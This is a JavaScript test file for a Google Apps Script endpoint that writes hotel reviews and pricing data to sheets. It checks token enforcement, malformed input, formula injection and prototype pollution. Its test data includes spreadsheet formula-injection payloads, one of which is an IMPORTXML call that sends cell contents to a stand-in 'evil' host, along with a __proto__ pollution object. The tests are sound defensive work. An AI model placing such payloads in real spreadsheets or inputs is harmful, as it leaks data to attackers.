// Apps Script endpoint chaos/security tests on a fake SpreadsheetApp (no Google calls).
const fs = require('fs'); const vm = require('vm'); const assert = require('assert');
function makeSheet() { const rows = []; return { rows, appendRow: r => rows.push([...r]), getRange: (row, col, nr = 1, nc = 1) => ({ setFontWeight() { return this; }, setValue: v => { while (rows.length < row) rows.push([]); rows[row - 1][col - 1] = v; }, setValues: vals => vals.forEach((v, i) => { while (rows.length < row + i) rows.push([]); v.forEach((x, j) => { rows[row - 1 + i][col - 1 + j] = x; }); }), getValues: () => rows.slice(row - 1, row - 1 + nr).map(r => r.slice(col - 1, col - 1 + nc)), getDisplayValues: () => rows.slice(row - 1, row - 1 + nr).map(r => r.slice(col - 1, col - 1 + nc).map(x => x == null ? '' : String(x))) }), getLastColumn: () => Math.max(0, ...rows.map(r => r.length)), getLastRow: () => rows.length, setFrozenRows() {}, deleteRow: n => rows.splice(n - 1, 1), getDataRange: () => ({ getValues: () => rows.map(r => [...r]), getDisplayValues: () => rows.map(r => r.map(x => x == null ? '' : String(x))) }) }; }
const sheets = {}; const ss = { getSheetByName: n => sheets[n] || null, insertSheet: n => (sheets[n] = makeSheet()) };
const out = s => ({ setMimeType() { return this; }, getContent: () => s });
const ctx = { SpreadsheetApp: { getActive: () => ss }, PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k === 'TOKEN' ? 'secret-token-123' : null) }) }, Logger: { log() {} }, ContentService: { createTextOutput: out, MimeType: { JSON: 'json' } }, Utilities: { getUuid: () => 'id-' + Math.random().toString(16).slice(2), formatDate: () => '2026-12-08 13:00:00' }, Session: { getScriptTimeZone: () => 'Asia/Kolkata' }, console };
vm.createContext(ctx); vm.runInContext(fs.readFileSync(require('path').join(__dirname, '..', 'Code.gs'), 'utf8'), ctx);
const get = p => JSON.parse(ctx.doGet({ parameter: p }).getContent());
const post = (body) => JSON.parse(ctx.doPost({ postData: { contents: typeof body === 'string' ? body : JSON.stringify(body) }, parameter: {} }).getContent());
let n = 0; const t = (name, fn) => { fn(); n++; console.log('PASS', name); };

t('GET without token is rejected', () => assert.equal(get({ action: 'properties' }).ok, false));
t('GET with wrong token is rejected', () => assert.equal(get({ action: 'pricing', token: 'nope' }).ok, false));
t('GET unknown action is rejected', () => assert.equal(get({ action: 'dropTables', token: 'secret-token-123' }).ok, false));
t('GET reviews/reviewLog/ratingHistory return {ok,data} with no sheets yet', () => {
  for (const a of ['reviews', 'reviewLog', 'ratingHistory']) { const r = get({ action: a, token: 'secret-token-123' }); assert.equal(r.ok, true); assert.ok(Array.isArray(r.data)); }
});
t('POST malformed JSON does not crash', () => assert.equal(post('{not json').ok, false));
t('POST wrong token is rejected for every write action', () => {
  for (const action of ['addProperty', 'updateProperty', 'deleteProperty', 'removeProperty', 'saveReviews']) assert.equal(post({ token: 'nope', action, property_name: 'X', city: 'Y', property_id: 'x', property: 'X', site: 'goibibo' }).ok, false, action);
});
t('addProperty with formula/XSS-like name is stored as plain text, never executed', () => {
  const r = post({ token: 'secret-token-123', action: 'addProperty', property_name: '=IMPORTXML("http://x")<script>', city: 'Pune' });
  assert.equal(r.ok, true);
  const row = sheets.Property_Master.rows.find(x => String(x[1]).includes('IMPORTXML')); assert.ok(String(row[1]).startsWith("'="), 'stored as plain text');
  assert.ok(row, 'stored as text');
});
t('removeProperty refuses when id and name do not match', () => {
  const id = sheets.Property_Master.rows.find(x => String(x[1]).includes('IMPORTXML'))[0];
  assert.equal(post({ token: 'secret-token-123', action: 'removeProperty', property_id: id, property_name: 'Housr Q City' }).ok, false);
  assert.equal(post({ token: 'secret-token-123', action: 'removeProperty', property_id: id, property_name: "'=IMPORTXML(\"http://x\")<script>" }).ok, true);
});
t('saveReviews with broken reviews_json keeps going (snapshot saved, no log rows)', () => {
  const r = post({ token: 'secret-token-123', action: 'saveReviews', property: 'P', site: 'goibibo', rating: 4, reviews_json: '{{broken' });
  assert.equal(r.ok, true); assert.equal(r.new_reviews, 0);
});
t('saveReviews with a huge payload is capped, not crashing', () => {
  const big = JSON.stringify(Array.from({ length: 3000 }, (_, i) => ({ id: 'go-' + i, rating: 5, text: 'x'.repeat(50) })));
  const r = post({ token: 'secret-token-123', action: 'saveReviews', property: 'P2', site: 'goibibo', rating: 4, reviews_json: big });
  assert.equal(r.ok, true);
});
t('capture POST with missing fields is rejected', () => assert.equal(post({ token: 'secret-token-123', property: 'X' }).ok, false));
console.log(`\n${n} Apps Script chaos/security checks passed`);
t('formula injection: review text, coupon and property fields starting with = + - @ are stored as text', () => {
  post({ token: 'secret-token-123', action: 'saveReviews', property: 'P3', city: 'C', site: 'goibibo', rating: 4,
    reviews_json: JSON.stringify([{ id: 'go-x', rating: 1, text: '=IMPORTXML("http://evil/?"&A1,"//x")', author: '+Evil', title: '@cmd', when: '1 Dec, 2026' }]) });
  const log = sheets.Review_Log.rows.find(r => r[0] === 'go-x');
  assert.equal(log[6], `'=IMPORTXML("http://evil/?"&A1,"//x")`);
  assert.equal(log[7], "'+Evil"); assert.equal(log[5], "'@cmd");
  const cr = post({ token: 'secret-token-123', checkin: '2026-12-08', checkout: '2026-12-09', property: 'Housr Q City', city: 'Hyderabad', site: 'goibibo', coupon_name: '=1+1', final: 999, sold_out: 'NO' }); console.log('capture response', JSON.stringify(cr), Object.keys(sheets));
  const raw = sheets.Raw.rows.find(r => r[3] === 'Housr Q City');
  assert.ok(raw.every(c => typeof c !== 'string' || !/^[=+\-@]/.test(c)), 'no Raw cell starts with a formula character');
});
t('prototype-pollution keys are dropped from input', () => {
  const r = post(JSON.parse('{"token":"secret-token-123","action":"saveReviews","property":"P4","site":"goibibo","__proto__":{"polluted":true}}'));
  assert.equal(r.ok, true); assert.equal(({}).polluted, undefined);
});
console.log(`${n} checks total`);
